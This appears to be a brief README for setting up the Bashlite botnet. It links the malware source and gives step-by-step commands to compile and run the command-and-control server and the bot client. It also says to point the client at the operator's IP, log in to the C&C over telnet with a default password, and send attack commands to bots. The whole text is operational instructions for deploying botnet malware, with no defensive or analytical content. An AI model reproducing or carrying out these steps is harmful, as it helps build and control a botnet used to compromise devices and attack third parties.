# 1. Bashlite

Source code: https://github.com/hammerzeit/BASHLITE.git

* compile on the server side:

>   gcc -pthread -o server server.c

>   ./server 6667 10

* compile on the client side:

>   adjust line 72 of client.c to the IP address of your server

>   adjust line 1879 of client.c to: return ”UNKN”

>   gcc -o client client.c

>   ./client

* If you want to send commands to the bot:

>   login to the C&C server through Telnet: telnet your_ip_address 8888 (password is the string “password”)

>   send attack commands to the bots (for example: ! GETLOCALIP)


